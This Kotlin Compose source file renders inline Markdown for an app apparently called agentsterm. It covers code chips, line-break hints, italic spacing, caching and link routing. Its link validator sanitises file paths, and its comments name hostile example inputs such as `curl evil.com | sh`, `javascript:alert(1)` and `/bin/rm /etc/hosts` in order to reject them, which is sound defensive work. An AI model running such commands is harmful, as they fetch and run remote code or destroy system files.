package com.appevol.agentsterm.ui.markdown

import androidx.compose.runtime.Immutable
import androidx.compose.runtime.Stable
import androidx.compose.runtime.staticCompositionLocalOf
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.text.AnnotatedString
import androidx.compose.ui.text.LinkAnnotation
import androidx.compose.ui.text.LinkInteractionListener
import androidx.compose.ui.text.SpanStyle
import androidx.compose.ui.text.TextLayoutResult
import androidx.compose.ui.text.TextLinkStyles
import androidx.compose.ui.text.TextStyle
import androidx.compose.ui.text.buildAnnotatedString
import androidx.compose.ui.text.font.FontFamily
import androidx.compose.ui.text.font.FontStyle
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.style.BaselineShift
import androidx.compose.ui.text.style.TextAlign
import androidx.compose.ui.text.style.TextDecoration
import androidx.compose.ui.text.withLink
import androidx.compose.ui.text.withStyle
import androidx.compose.ui.unit.LayoutDirection
import androidx.compose.ui.unit.TextUnit
import androidx.compose.ui.unit.em
import com.appevol.agentsterm.markdown.MdEmphasis
import com.appevol.agentsterm.markdown.MdInline
import com.appevol.agentsterm.trace.AppTrace
import com.appevol.agentsterm.trace.appTrace
import java.net.URLDecoder
import java.util.LinkedHashMap
import java.util.concurrent.atomic.AtomicReference

/** Marks an inline code span, padding included. [MarkdownInlineText] draws a chip behind it. */
internal const val INLINE_CODE_TAG = "md-inline-code"

/** Tag of the [LinkAnnotation.Clickable] on links that point at a VM path rather than the web. */
const val FILE_LINK_TAG = "file-link"

/** Inline code size relative to the surrounding text, so code in a heading scales with it. */
internal const val INLINE_CODE_EM = 0.84f
private const val FILE_LINK_EM = 0.9f

/*
 * Some characters in the text built here are not part of the message. They only steer layout:
 * chip padding, places where a line may break, places where it must not. All of them are
 * invisible, and [withoutLayoutOnlyChars] takes them out of copied text.
 */

/**
 * Word joiner: invisible, and forbids a line break where it stands. Android breaks lines after `/`
 * and `-` by itself, which strands the `/` of `/tmp/s.png` or the `--` of `--flag` at the end of a
 * line. In code, lines break only where [codeBreakPoints] says.
 */
private const val NO_BREAK = '\u2060'

/**
 * The chip's side padding is a real character, so the text around the chip makes room for it and
 * nothing overlaps. A no-break space keeps the padding attached to the code when lines wrap; the
 * small font size sets its width (0.6 of an em in a monospace font, so about 3sp in body text).
 *
 * The padding is written as a no-break space next to a word joiner. Nobody types that pair, so
 * copied text can be cleaned of the padding without touching a no-break space the author wrote.
 */
private const val CHIP_PAD = '\u00A0'
private const val CHIP_PAD_START = "$CHIP_PAD$NO_BREAK"
private const val CHIP_PAD_END = "$NO_BREAK$CHIP_PAD"
private const val CHIP_PAD_EM = 0.15f
private const val SCRIPT_EM = 0.72f

/**
 * Extra advance added to an upright space immediately following an italic span to compensate for
 * synthetic oblique overhang (`textSkewX = -0.25f`, ~0.14–0.18em at x-height/cap-height), which
 * otherwise collapses narrow spaces such as Plus Jakarta Sans's 0.17em space into `summarywith`.
 */
private const val ITALIC_SPACE_CORRECTION_EM = 0.14f

/**
 * Monospace NBSP pad (`0.60 * 0.20 = 0.12em`) inserted before upright tall punctuation directly
 * following an italic glyph (such as `(*half*)` or `*really*!`) so the slanted top-right does not
 * collide with the upright punctuation. Stripped by [withoutLayoutOnlyChars].
 */
private const val ITALIC_PUNCT_PAD_EM = 0.20f

private const val ITALIC_TALL_FOLLOWING_PUNCT = ")]}!?:;/\"'\u201D\u2019\u00BB\u203A"

private val ITALIC_SPACE_CORRECTION_STYLE = SpanStyle(letterSpacing = ITALIC_SPACE_CORRECTION_EM.em)

private val ITALIC_PUNCT_PAD_STYLE =
    SpanStyle(fontFamily = MarkdownMonoFont, fontSize = ITALIC_PUNCT_PAD_EM.em)

/** Zero-width space: an invisible place where a line may break. */
private const val BREAK_HINT = '​'

/**
 * Code "words" at least this long get [BREAK_HINT]s. Shorter ones stay whole and move to the next
 * line instead, as a word would.
 */
private const val BREAKABLE_WORD_LENGTH = 20

/**
 * A hint is never this close to either end of a word, so no stub of 1-3 characters is split off.
 */
private const val MIN_BREAK_FRAGMENT = 4

private const val BREAK_AFTER = "/\\._-:,;=&?|@#"

/** Android would break a line after these; inside a code word [NO_BREAK] stops it. */
private const val NATIVE_BREAK_AFTER = "/-"

/** Called when a link is tapped: web links get the URL, file links get the VM path. */
fun interface MarkdownLinkHandler {
    fun onLink(target: String, isWeb: Boolean)
}

/**
 * Stable indirection between cached [AnnotatedString] link listeners and the currently mounted UI
 * [MarkdownLinkHandler].
 *
 * Cached inline text delegates link clicks through [dispatch] rather than capturing a
 * Context-holding handler directly, so recreating `rememberMarkdownLinkHandler()` across Chat ↔ PTY
 * or route transitions never invalidates [InlineTextCache] or its code-chip cache, and unmounting
 * detaches the old handler cleanly without leaking an Activity.
 */
@Stable
class MarkdownLinkRouter {
    private val handlerRef = AtomicReference<MarkdownLinkHandler?>(null)

    /** Whether a UI handler is currently attached; exposed for tests. */
    val isAttached: Boolean
        get() = handlerRef.get() != null

    fun attach(handler: MarkdownLinkHandler) {
        handlerRef.set(handler)
    }

    /**
     * Detaches [handler] only if it is still the active instance (`===`), so overlapping Compose
     * mount/unmount transitions can never clobber a newly attached handler.
     */
    fun detach(handler: MarkdownLinkHandler) {
        handlerRef.compareAndSet(handler, null)
    }

    fun dispatch(target: String, isWeb: Boolean) {
        handlerRef.get()?.onLink(target, isWeb)
    }

    fun clear() {
        handlerRef.set(null)
    }
}

/** Pure visual tokens for inline Markdown spans (zero callbacks or Context references). */
@Immutable
data class InlineTextStyle(
    val codeColor: Color,
    val linkColor: Color,
)

@Immutable
data class BuiltInlineText(
    val text: AnnotatedString,
    val hasCode: Boolean,
)

/**
 * Layout parameters beyond [AnnotatedString] identity and measured width that can change [CodeChip]
 * geometry for the same built text (e.g. font size/family/weight, line height, alignment, or RTL
 * layout direction).
 */
@Immutable
internal data class CodeChipLayoutKey(
    val codeFontSizePx: Float,
    val textAlign: TextAlign = TextAlign.Start,
    val layoutDirection: LayoutDirection = LayoutDirection.Ltr,
    val fontFamily: FontFamily? = null,
    val fontWeight: FontWeight? = null,
    val lineHeight: TextUnit = TextUnit.Unspecified,
) {
    companion object {
        fun from(
            codeFontSizePx: Float,
            textStyle: TextStyle,
            textAlign: TextAlign,
            layoutDirection: LayoutDirection,
        ): CodeChipLayoutKey =
            CodeChipLayoutKey(
                codeFontSizePx = codeFontSizePx,
                textAlign = textAlign,
                layoutDirection = layoutDirection,
                fontFamily = textStyle.fontFamily,
                fontWeight = textStyle.fontWeight,
                lineHeight = textStyle.lineHeight,
            )

        fun from(layout: TextLayoutResult, codeFontSizePx: Float): CodeChipLayoutKey {
            val style = layout.layoutInput.style
            return CodeChipLayoutKey(
                codeFontSizePx = codeFontSizePx,
                textAlign = style.textAlign,
                layoutDirection = layout.layoutInput.layoutDirection,
                fontFamily = style.fontFamily,
                fontWeight = style.fontWeight,
                lineHeight = style.lineHeight,
            )
        }
    }
}

/**
 * Bounded LRU cache of built [BuiltInlineText] instances (keyed by value-stable inline content +
 * pure visual [InlineTextStyle], with an O(1) identity fast-path so scroll never re-hashes
 * unchanged inline lists) and computed [CodeChip] lists (keyed by value-stable [AnnotatedString] +
 * measured layout width + [CodeChipLayoutKey]).
 *
 * Links built by this cache route taps through [linkRouter], so recreating UI link handlers across
 * Chat ↔ PTY or route switches never invalidates cached text or code chips.
 */
class InlineTextCache(
    private val maxEntries: Int = DEFAULT_MAX_ENTRIES,
    private val maxChipEntries: Int = maxEntries,
    val linkRouter: MarkdownLinkRouter = MarkdownLinkRouter(),
) {
    private val routedLinkHandler = MarkdownLinkHandler(linkRouter::dispatch)

    private val identityLookup =
        object : LinkedHashMap<IdentityKey, ValueKey>(64, 0.75f, true) {
            override fun removeEldestEntry(
                eldest: MutableMap.MutableEntry<IdentityKey, ValueKey>?,
            ): Boolean = size > maxEntries
        }

    private val map =
        object : LinkedHashMap<ValueKey, CacheEntry>(64, 0.75f, true) {
            override fun removeEldestEntry(
                eldest: MutableMap.MutableEntry<ValueKey, CacheEntry>?,
            ): Boolean = size > maxEntries
        }

    private val chipMap =
        object : LinkedHashMap<CodeChipKey, List<CodeChip>>(64, 0.75f, true) {
            override fun removeEldestEntry(
                eldest: MutableMap.MutableEntry<CodeChipKey, List<CodeChip>>?,
            ): Boolean = size > maxChipEntries
        }

    /** Number of cache misses (fresh [buildInlineText] calls); exposed for tests. */
    var buildCount: Int = 0
        private set

    /** Number of chip cache misses (fresh [inlineCodeChips] calls); exposed for tests. */
    var chipBuildCount: Int = 0
        private set

    fun getOrBuild(content: List<MdInline>, style: InlineTextStyle): BuiltInlineText {
        val idKey = IdentityKey(content, style)
        identityLookup[idKey]?.let { knownKey ->
            val entry = map[knownKey]
            if (entry != null) {
                if (entry.canonicalKey !== knownKey) {
                    identityLookup[idKey] = entry.canonicalKey
                }
                return entry.built
            }
            identityLookup.remove(idKey)
        }
        val valueKey = ValueKey(content, style, content.hashCode())
        map[valueKey]?.let { entry ->
            identityLookup[idKey] = entry.canonicalKey
            return entry.built
        }
        buildCount++
        val built = buildInlineTextWithMeta(content, style, routedLinkHandler)
        map[valueKey] = CacheEntry(canonicalKey = valueKey, built = built)
        identityLookup[idKey] = valueKey
        return built
    }

    internal fun getCodeChips(
        text: AnnotatedString,
        widthPx: Int,
        layoutKey: CodeChipLayoutKey,
    ): List<CodeChip>? = chipMap[CodeChipKey(text, widthPx, layoutKey)]

    internal fun getOrComputeCodeChips(
        layout: TextLayoutResult,
        codeFontSizePx: Float,
        layoutKey: CodeChipLayoutKey = CodeChipLayoutKey.from(layout, codeFontSizePx),
        textKey: AnnotatedString = layout.layoutInput.text,
    ): List<CodeChip> {
        val key = CodeChipKey(textKey, layout.size.width, layoutKey)
        chipMap[key]?.let {
            return it
        }
        chipBuildCount++
        val chips = inlineCodeChips(layout, codeFontSizePx)
        chipMap[key] = chips
        return chips
    }

    val entryCount: Int
        get() = map.size

    internal val chipEntryCount: Int
        get() = chipMap.size

    fun clear() {
        identityLookup.clear()
        map.clear()
        chipMap.clear()
    }

    private class CacheEntry(
        val canonicalKey: ValueKey,
        val built: BuiltInlineText,
    )

    private class IdentityKey(
        private val content: List<MdInline>,
        private val style: InlineTextStyle,
    ) {
        private val cachedHash: Int = System.identityHashCode(content) * 31 + style.hashCode()

        override fun equals(other: Any?): Boolean =
            other is IdentityKey && content === other.content && style == other.style

        override fun hashCode(): Int = cachedHash
    }

    private class ValueKey(
        private val content: List<MdInline>,
        private val style: InlineTextStyle,
        contentHash: Int,
    ) {
        private val cachedHash: Int = contentHash * 31 + style.hashCode()

        override fun equals(other: Any?): Boolean {
            if (this === other) return true
            if (other !is ValueKey) return false
            if (cachedHash != other.cachedHash) return false
            if (style != other.style) return false
            return content === other.content || content == other.content
        }

        override fun hashCode(): Int = cachedHash
    }

    private class CodeChipKey(
        private val text: AnnotatedString,
        private val widthPx: Int,
        private val layoutKey: CodeChipLayoutKey,
    ) {
        private val cachedHash: Int = computeHashCode()

        private fun computeHashCode(): Int {
            var result = text.text.hashCode()
            result = 31 * result + text.spanStyles.size
            result = 31 * result + widthPx
            result = 31 * result + layoutKey.hashCode()
            return result
        }

        override fun equals(other: Any?): Boolean {
            if (this === other) return true
            if (other !is CodeChipKey) return false
            if (cachedHash != other.cachedHash) return false
            if (widthPx != other.widthPx || layoutKey != other.layoutKey) return false
            if (text === other.text) return true
            return hasSameChipLayout(text, other.text)
        }

        override fun hashCode(): Int = cachedHash
    }

    companion object {
        // Heavy chat tabs with multi-row tables and lists easily exceed 512 inline runs; a 2048
        // per-tab cap prevents scroll-time LRU thrashing and cascading CodeChip misses.
        const val DEFAULT_MAX_ENTRIES = 2048
    }
}

private fun hasSameChipLayout(a: AnnotatedString, b: AnnotatedString): Boolean =
    a.text == b.text &&
        a.spanStyles == b.spanStyles &&
        a.paragraphStyles == b.paragraphStyles &&
        a.getStringAnnotations(INLINE_CODE_TAG, 0, a.length) ==
            b.getStringAnnotations(INLINE_CODE_TAG, 0, b.length) &&
        sameLinkLayoutSpans(a, b)

private fun sameLinkLayoutSpans(a: AnnotatedString, b: AnnotatedString): Boolean {
    val linksA = a.getLinkAnnotations(0, a.length)
    val linksB = b.getLinkAnnotations(0, b.length)
    if (linksA.size != linksB.size) return false
    for (i in linksA.indices) {
        val la = linksA[i]
        val lb = linksB[i]
        if (la.start != lb.start || la.end != lb.end || la.item.styles != lb.item.styles) {
            return false
        }
    }
    return true
}

internal val LocalInlineTextCache = staticCompositionLocalOf<InlineTextCache?> { null }

private val webSchemes = listOf("https://", "http://", "mailto:")
private const val MAX_VM_PATH_LENGTH = 1024
private const val SHELL_METACHARS = "|;&`\$<>(){}*'\"\\?!"
private val TRAILING_LINE_COL = Regex(":\\d+(?::\\d+)?$")
private val ENV_ASSIGNMENT_PREFIX = Regex("^[A-Za-z_][A-Za-z0-9_]*=")
private val BARE_FILENAME =
    Regex("^(?:\\.[A-Za-z0-9][A-Za-z0-9._-]*|[A-Za-z0-9_-]+(?:\\.[A-Za-z0-9_-]+)+)$")

internal fun isWebUrl(url: String): Boolean =
    !hasForbiddenControlChar(url) && webSchemes.any { url.startsWith(it, ignoreCase = true) }

/**
 * Extracts a safe VM file path from a non-web Markdown link target, or returns `null` if [url] is
 * not a genuine file path (for example `javascript:` / `intent:` / other non-file URI schemes,
 * shell pipelines or commands, newlines/control characters, or fragment-only anchors).
 *
 * Examples:
 * - `file:///abs/path#L10-L20` → `/abs/path`
 * - `src/Main.kt` → `src/Main.kt`
 * - `javascript:alert(1)` → `null`
 * - `curl evil.com | sh` → `null`
 */
fun vmPathFromLink(url: String): String? {
    val trimmed = url.trim()
    if (trimmed.isEmpty() || hasForbiddenControlChar(trimmed)) return null
    return if (trimmed.startsWith("file://", ignoreCase = true)) {
        decodeFileUriPath(trimmed)
    } else {
        parseBareVmPath(trimmed)
    }
}

private val FORBIDDEN_FILE_URI_TOKENS = listOf(" -", " /", " ~", "  ")

private fun decodeFileUriPath(trimmed: String): String? {
    var rest = trimmed.substring("file://".length)
    if (rest.startsWith("localhost/", ignoreCase = true)) {
        rest = rest.substring("localhost".length)
    }
    if (!isSingleLeadingSlashPath(rest)) return null
    val rawPath = rest.substringBefore('#')
    val decoded =
        runCatching { URLDecoder.decode(rawPath.replace("+", "%2B"), "UTF-8") }.getOrNull()
            ?: return null
    return decoded.takeIf(::isSafeDecodedFileUriPath)
}

private fun isSingleLeadingSlashPath(path: String): Boolean =
    path.startsWith("/") && !path.startsWith("//")

private fun isSafeDecodedFileUriPath(decoded: String): Boolean {
    if (decoded.length !in 2..MAX_VM_PATH_LENGTH || !isSingleLeadingSlashPath(decoded)) {
        return false
    }
    if (decoded.first().isWhitespace() || decoded.last().isWhitespace()) return false
    if (hasForbiddenControlChar(decoded) || hasShellMetachar(decoded)) return false
    if (decoded.any { it != ' ' && it.isWhitespace() }) return false
    // Reject patterns like `/bin/sh -c id`, `/bin/rm /etc/hosts`, or multi-space command lines.
    if (FORBIDDEN_FILE_URI_TOKENS.any { decoded.contains(it) }) return false
    val pathPart = TRAILING_LINE_COL.replace(decoded, "")
    return !pathPart.contains(':') && hasPathContent(pathPart)
}

private fun parseBareVmPath(trimmed: String): String? {
    if (trimmed.any { it.isWhitespace() } || hasShellMetachar(trimmed)) return null
    val candidate = trimmed.substringBefore('#')
    if (candidate.isEmpty() || candidate.length > MAX_VM_PATH_LENGTH) return null
    if (candidate.startsWith("-") || candidate.startsWith("//")) return null
    if (ENV_ASSIGNMENT_PREFIX.containsMatchIn(candidate)) return null

    val pathPart = TRAILING_LINE_COL.replace(candidate, "")
    if (pathPart.isEmpty() || pathPart.contains(':')) return null
    if (pathPart.startsWith("~") && !pathPart.startsWith("~/")) return null

    val looksLikePath =
        if (pathPart.contains('/')) {
            hasPathContent(pathPart)
        } else {
            BARE_FILENAME.matches(pathPart)
        }
    return if (looksLikePath) candidate else null
}

private fun hasForbiddenControlChar(text: String): Boolean = text.any { ch ->
    ch.isISOControl() || ch == '\u2028' || ch == '\u2029'
}

private fun hasShellMetachar(text: String): Boolean = text.any { it in SHELL_METACHARS }

private fun hasPathContent(path: String): Boolean = path.any {
    it != '/' && it != '.' && it != '~' && !it.isWhitespace()
}

private fun isCodeBreakBoundary(prev: Char, cur: Char): Boolean {
    val afterSeparator = prev in BREAK_AFTER && cur.isLetterOrDigit()
    val camelHump = prev.isLowerCase() && cur.isUpperCase()
    return afterSeparator || camelHump
}

/**
 * Where a long code word may break: after a separator (`/`, `.`, `_`, …) and at camelCase humps.
 * Returns the indices a break may come before.
 */
internal fun codeBreakPoints(word: String): List<Int> {
    if (word.length < BREAKABLE_WORD_LENGTH) return emptyList()
    val end = word.length - MIN_BREAK_FRAGMENT
    var out: MutableList<Int>? = null
    for (i in MIN_BREAK_FRAGMENT..end) {
        if (isCodeBreakBoundary(word[i - 1], word[i])) {
            val list = out ?: ArrayList<Int>(4).also { out = it }
            list.add(i)
        }
    }
    return out ?: emptyList()
}

/**
 * Appends code so that a word too long for one line breaks at a sensible place instead of wherever
 * the line happens to end.
 */
private fun AnnotatedString.Builder.appendBreakableCode(code: String) {
    var i = 0
    while (i < code.length) {
        if (code[i].isWhitespace()) {
            append(code[i])
            i++
            continue
        }
        var end = i
        while (end < code.length && !code[end].isWhitespace()) end++
        val word = code.substring(i, end)
        val breakPoints = codeBreakPoints(word)
        var bpIdx = 0
        for (at in word.indices) {
            if (bpIdx < breakPoints.size && breakPoints[bpIdx] == at) {
                append(BREAK_HINT)
                bpIdx++
            } else if (at > 0 && word[at - 1] in NATIVE_BREAK_AFTER) {
                append(NO_BREAK)
            }
            append(word[at])
        }
        i = end
    }
}

private fun AnnotatedString.Builder.appendCode(code: String, style: InlineTextStyle) {
    if (code.isEmpty()) return
    val pad = SpanStyle(fontFamily = MarkdownMonoFont, fontSize = CHIP_PAD_EM.em)
    pushStringAnnotation(INLINE_CODE_TAG, "")
    withStyle(pad) { append(CHIP_PAD_START) }
    withStyle(
        SpanStyle(
            fontFamily = MarkdownMonoFont,
            color = style.codeColor,
            fontSize = INLINE_CODE_EM.em,
        ),
    ) {
        appendBreakableCode(code)
    }
    withStyle(pad) { append(CHIP_PAD_END) }
    pop()
}

private class ItalicSpan(val start: Int, val end: Int)

private class InlineBuildState {
    var hasCode: Boolean = false
    var italicDepth: Int = 0
    var pendingItalicPunctPad: Boolean = false
    var italicSpans: ArrayList<ItalicSpan>? = null

    fun recordItalicSpan(start: Int, end: Int) {
        val list = italicSpans ?: ArrayList<ItalicSpan>(2).also { italicSpans = it }
        list.add(ItalicSpan(start, end))
    }
}

private fun AnnotatedString.Builder.appendLink(
    link: MdInline.Link,
    style: InlineTextStyle,
    linkHandler: MarkdownLinkHandler?,
    state: InlineBuildState,
) {
    val target = link.target
    val web = isWebUrl(target)
    val filePath = if (web) null else vmPathFromLink(target)
    if (!web && filePath == null) {
        appendInlines(link.children, style, linkHandler, state)
        return
    }
    val styles =
        TextLinkStyles(
            style =
                SpanStyle(
                    color = style.linkColor,
                    textDecoration = if (web) TextDecoration.Underline else null,
                    // A path is shown the way code is: monospace and slightly smaller.
                    fontFamily = if (web) null else MarkdownMonoFont,
                    fontSize = if (web) TextUnit.Unspecified else FILE_LINK_EM.em,
                ),
            pressedStyle = SpanStyle(background = style.linkColor.copy(alpha = 0.16f)),
        )
    val annotation =
        if (web) {
            LinkAnnotation.Url(
                url = target,
                styles = styles,
                linkInteractionListener =
                    linkHandler?.let { h -> LinkInteractionListener { h.onLink(target, true) } },
            )
        } else {
            // A path on the VM cannot be opened on the phone; the handler gets the path instead.
            val path = requireNotNull(filePath)
            LinkAnnotation.Clickable(
                tag = FILE_LINK_TAG,
                styles = styles,
                linkInteractionListener =
                    linkHandler?.let { h -> LinkInteractionListener { h.onLink(path, false) } },
            )
        }
    withLink(annotation) { appendInlines(link.children, style, linkHandler, state) }
}

private fun emphasisSpanStyle(emphasis: MdEmphasis): SpanStyle =
    when (emphasis) {
        MdEmphasis.Italic -> SpanStyle(fontStyle = FontStyle.Italic)
        MdEmphasis.Bold -> SpanStyle(fontWeight = FontWeight.SemiBold)
        MdEmphasis.Strikethrough -> SpanStyle(textDecoration = TextDecoration.LineThrough)
        MdEmphasis.Superscript ->
            SpanStyle(baselineShift = BaselineShift.Superscript, fontSize = SCRIPT_EM.em)
        MdEmphasis.Subscript ->
            SpanStyle(baselineShift = BaselineShift.Subscript, fontSize = SCRIPT_EM.em)
    }

private fun AnnotatedString.Builder.appendInline(
    inline: MdInline,
    style: InlineTextStyle,
    linkHandler: MarkdownLinkHandler?,
    state: InlineBuildState,
) {
    when (inline) {
        is MdInline.Text -> appendTextInline(inline.text, state)

        is MdInline.Code -> {
            if (inline.code.isNotEmpty()) {
                state.pendingItalicPunctPad = false
                appendCode(inline.code, style)
                state.hasCode = true
            }
        }

        is MdInline.Styled -> appendStyledInline(inline, style, linkHandler, state)

        is MdInline.Link ->
            if (inline.target.isEmpty()) {
                appendInlines(inline.children, style, linkHandler, state)
            } else {
                appendLink(inline, style, linkHandler, state)
            }

        is MdInline.Image -> appendImageInline(inline, style, linkHandler, state)

        is MdInline.FootnoteRef -> appendFootnoteRefInline(inline, style, state)

        MdInline.LineBreak -> {
            state.pendingItalicPunctPad = false
            append('\n')
        }
    }
}

private fun AnnotatedString.Builder.appendTextInline(text: String, state: InlineBuildState) {
    if (text.isEmpty()) return
    if (state.pendingItalicPunctPad) {
        state.pendingItalicPunctPad = false
        if (state.italicDepth == 0 && text[0] in ITALIC_TALL_FOLLOWING_PUNCT) {
            withStyle(ITALIC_PUNCT_PAD_STYLE) { append(CHIP_PAD_END) }
        }
    }
    append(text)
}

private fun AnnotatedString.Builder.appendStyledInline(
    inline: MdInline.Styled,
    style: InlineTextStyle,
    linkHandler: MarkdownLinkHandler?,
    state: InlineBuildState,
) {
    if (inline.emphasis != MdEmphasis.Italic) {
        withStyle(emphasisSpanStyle(inline.emphasis)) {
            appendInlines(inline.children, style, linkHandler, state)
        }
        return
    }
    state.pendingItalicPunctPad = false
    val isOutermost = state.italicDepth == 0
    val start = length
    state.italicDepth++
    try {
        withStyle(emphasisSpanStyle(inline.emphasis)) {
            appendInlines(inline.children, style, linkHandler, state)
        }
    } finally {
        state.italicDepth--
    }
    if (isOutermost && length > start) {
        state.recordItalicSpan(start, length)
        state.pendingItalicPunctPad = endsWithVisibleItalicGlyph(inline.children)
    }
}

private fun AnnotatedString.Builder.appendImageInline(
    inline: MdInline.Image,
    style: InlineTextStyle,
    linkHandler: MarkdownLinkHandler?,
    state: InlineBuildState,
) {
    val label = inline.alt.ifBlank { inline.target }
    if (inline.target.isEmpty()) {
        if (label.isNotEmpty()) {
            state.pendingItalicPunctPad = false
            append(label)
        }
    } else {
        appendLink(
            link = MdInline.Link(inline.target, listOf(MdInline.Text(label))),
            style = style,
            linkHandler = linkHandler,
            state = state,
        )
    }
}

private fun AnnotatedString.Builder.appendFootnoteRefInline(
    inline: MdInline.FootnoteRef,
    style: InlineTextStyle,
    state: InlineBuildState,
) {
    if (state.pendingItalicPunctPad) {
        state.pendingItalicPunctPad = false
        if (state.italicDepth == 0) {
            withStyle(ITALIC_PUNCT_PAD_STYLE) { append(CHIP_PAD_END) }
        }
    }
    withStyle(
        SpanStyle(
            baselineShift = BaselineShift.Superscript,
            fontSize = SCRIPT_EM.em,
            color = style.linkColor,
            fontWeight = FontWeight.Medium,
        ),
    ) {
        append('[')
        append(inline.index.toString())
        append(']')
    }
}

private fun endsWithVisibleItalicGlyph(children: List<MdInline>): Boolean {
    for (i in children.lastIndex downTo 0) {
        trailingVisibleItalicGlyph(children[i])?.let {
            return it
        }
    }
    return false
}

private fun trailingVisibleItalicGlyph(inline: MdInline): Boolean? =
    when (inline) {
        is MdInline.Text -> inline.text.lastOrNull()?.let(::isVisibleItalicGlyph)
        is MdInline.Styled ->
            if (inline.children.isEmpty()) null else endsWithVisibleItalicGlyph(inline.children)
        is MdInline.Link ->
            if (inline.children.isEmpty()) null else endsWithVisibleItalicGlyph(inline.children)
        is MdInline.Image ->
            inline.alt.ifBlank { inline.target }.lastOrNull()?.let { !it.isWhitespace() }
        is MdInline.Code,
        is MdInline.FootnoteRef,
        MdInline.LineBreak -> false
    }

private fun isVisibleItalicGlyph(ch: Char): Boolean =
    !ch.isWhitespace() && ch != CHIP_PAD && ch != NO_BREAK

private fun AnnotatedString.Builder.appendInlines(
    content: List<MdInline>,
    style: InlineTextStyle,
    linkHandler: MarkdownLinkHandler?,
    state: InlineBuildState,
) {
    for (inline in content) {
        appendInline(inline, style, linkHandler, state)
    }
}

private fun applyItalicSpaceCorrection(
    built: AnnotatedString,
    italicSpans: List<ItalicSpan>,
): AnnotatedString {
    val text = built.text
    val len = text.length
    var builder: AnnotatedString.Builder? = null
    for (i in italicSpans.indices) {
        val span = italicSpans[i]
        val end = span.end
        if (end <= span.start || end >= len) continue
        val nextItalicStart = if (i + 1 < italicSpans.size) italicSpans[i + 1].start else -1
        val spaceIndex = findItalicBoundarySpaceIndex(text, span.start, end, nextItalicStart)
        if (spaceIndex >= 0) {
            val b = builder ?: AnnotatedString.Builder(built).also { builder = it }
            b.addStyle(ITALIC_SPACE_CORRECTION_STYLE, spaceIndex, spaceIndex + 1)
        }
    }
    return builder?.toAnnotatedString() ?: built
}

private fun findItalicBoundarySpaceIndex(
    text: String,
    start: Int,
    end: Int,
    nextItalicStart: Int,
): Int {
    val len = text.length
    val lastChar = text[end - 1]
    if (lastChar == CHIP_PAD || lastChar == '\n') return -1
    if (lastChar == ' ') {
        val hasGlyphBefore =
            end - 1 > start && !text[end - 2].isWhitespace() && text[end - 2] != CHIP_PAD
        val nextIsUprightVisible = !text[end].isWhitespace() && end != nextItalicStart
        return if (hasGlyphBefore && nextIsUprightVisible) end - 1 else -1
    }
    if (lastChar.isWhitespace()) return -1
    if (text[end] != ' ') return -1
    val afterSpace = end + 1
    if (afterSpace >= len || text[afterSpace] == '\n' || afterSpace == nextItalicStart) return -1
    return end
}

fun buildInlineText(
    content: List<MdInline>,
    style: InlineTextStyle,
    linkHandler: MarkdownLinkHandler? = null,
): AnnotatedString = buildInlineTextWithMeta(content, style, linkHandler).text

internal fun buildInlineTextWithMeta(
    content: List<MdInline>,
    style: InlineTextStyle,
    linkHandler: MarkdownLinkHandler? = null,
): BuiltInlineText =
    appTrace(AppTrace.MARKDOWN_INLINE_BUILD) {
        val state = InlineBuildState()
        val rawText = buildAnnotatedString { appendInlines(content, style, linkHandler, state) }
        val spans = state.italicSpans
        val text = if (spans == null) rawText else applyItalicSpaceCorrection(rawText, spans)
        BuiltInlineText(text = text, hasCode = state.hasCode)
    }

/** What the user should get when copying [text]: the message without padding and break hints. */
fun withoutLayoutOnlyChars(text: String): String =
    text.replace(CHIP_PAD_START, "").replace(CHIP_PAD_END, "").filterNot {
        it == BREAK_HINT || it == NO_BREAK
    }

/**
 * Visible text stripped of Markdown layout-only characters alongside a per-character mapping back
 * into the raw [AnnotatedString] indices.
 */
internal class LayoutFreeTextMap(
    val cleanText: String,
    val cleanToRawIndex: IntArray,
)

/**
 * Strips invisible Markdown layout characters from [raw] and builds an index map back to [raw],
 * returning `null` when [raw] contains no layout-only characters (identity mapping fast path).
 */
internal fun extractLayoutFreeTextWithMap(raw: String): LayoutFreeTextMap? {
    if (raw.indexOf(NO_BREAK) < 0 && raw.indexOf(BREAK_HINT) < 0) return null
    val len = raw.length
    val clean = StringBuilder(len)
    val map = IntArray(len)
    var cleanLen = 0
    var i = 0
    while (i < len) {
        val ch = raw[i]
        val next = if (i + 1 < len) raw[i + 1] else '\u0000'
        when {
            ch == CHIP_PAD && next == NO_BREAK -> i += 2
            ch == NO_BREAK && next == CHIP_PAD -> i += 2
            ch == BREAK_HINT || ch == NO_BREAK -> i += 1
            else -> {
                clean.append(ch)
                map[cleanLen++] = i
                i += 1
            }
        }
    }
    return LayoutFreeTextMap(cleanText = clean.toString(), cleanToRawIndex = map)
}
